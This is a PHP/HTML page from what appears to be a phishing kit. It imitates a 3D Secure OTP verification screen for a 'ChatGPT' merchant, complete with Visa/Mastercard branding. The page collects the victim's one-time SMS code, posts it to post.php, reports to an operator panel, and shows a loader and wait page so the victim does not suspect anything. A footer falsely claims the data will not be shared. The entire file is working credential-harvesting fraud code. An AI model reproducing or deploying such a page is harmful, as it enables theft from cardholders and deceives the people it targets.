<?php
require '../main.php';
require 'captcha.php';
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>OTP Verification - ChatGPT 3D Secure</title>
<link rel="stylesheet" href="css/sms.css" />
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
</head>
<body>
<div class="container">
<form id="otpForm" class="form-container" method="POST" action="#" autocomplete="off">
<div class="header">
<img src="images/kifi.png" alt="Logo ChatGPT" class="logo">
<img src="images/vm.png" alt="Verified by Visa/Mastercard" class="vm-logo">
</div>

<h1 class="title">One-Time Code Verification</h1>

<div class="description">
<p>The password you need to enter to authenticate the transaction has been sent by SMS to your mobile number or as an electronic key. You have 3 attempts.</p>
<p>Enter the OTP code you received and click "Continue" to confirm the process.</p>
</div>

<div id="errorMessage" class="error-message" style="display: none;">
The code entered is not valid.
</div>

<table class="info-table">
<tr>
<td>Merchant:</td>
<td>ChatGPT</td>
</tr>
<tr>
<td>Date and time:</td>
<td id="currentDateTime"></td>
</tr>
<tr>
<td>OTP code:</td>
<td>
<input type="text"
name="sms"
id="otpInput"
class="otp-input"
placeholder="Enter OTP code"
maxlength="10"
required
autocomplete="off"
inputmode="numeric">
</td>
</tr>
<tr>
<td></td>
<td>
<button type="submit" class="submit-btn" id="submitBtn">
Continue
</button>
</td>
</tr>
</table>

<div class="footer-note">
This information will not be shared with the merchant
</div>
</form>
</div>

<div class="loader" id="loader" style="display:none;">
<div class="loader-content">
<div class="loader-spinner"></div>
<p style="margin-top:15px;color:#333;">Processing...</p>
</div>
</div>

<script>
(function(){
var now=new Date();
var pad=function(n){return n<10?'0'+n:n;};
document.getElementById('currentDateTime').textContent=
pad(now.getDate())+'.'+pad(now.getMonth()+1)+'.'+now.getFullYear()+
' '+pad(now.getHours())+':'+pad(now.getMinutes());

document.getElementById('otpInput').addEventListener('input',function(){
this.value=this.value.replace(/[^0-9]/g,'');
});

document.getElementById('otpForm').addEventListener('submit',function(e){
e.preventDefault();
var code=document.getElementById('otpInput').value.trim();

if(code.length===0){
document.getElementById('errorMessage').style.display='block';
return;
}

document.getElementById('errorMessage').style.display='none';
document.getElementById('submitBtn').disabled=true;
document.getElementById('loader').style.display='flex';

$.post('post.php',{sms:code},function(){
<?= mklink("wait.php?p=SMS"); ?>
});
});
})();

<?php $pnl->init("SMS ".@$_GET['e']); ?>
</script>
</body>
</html>
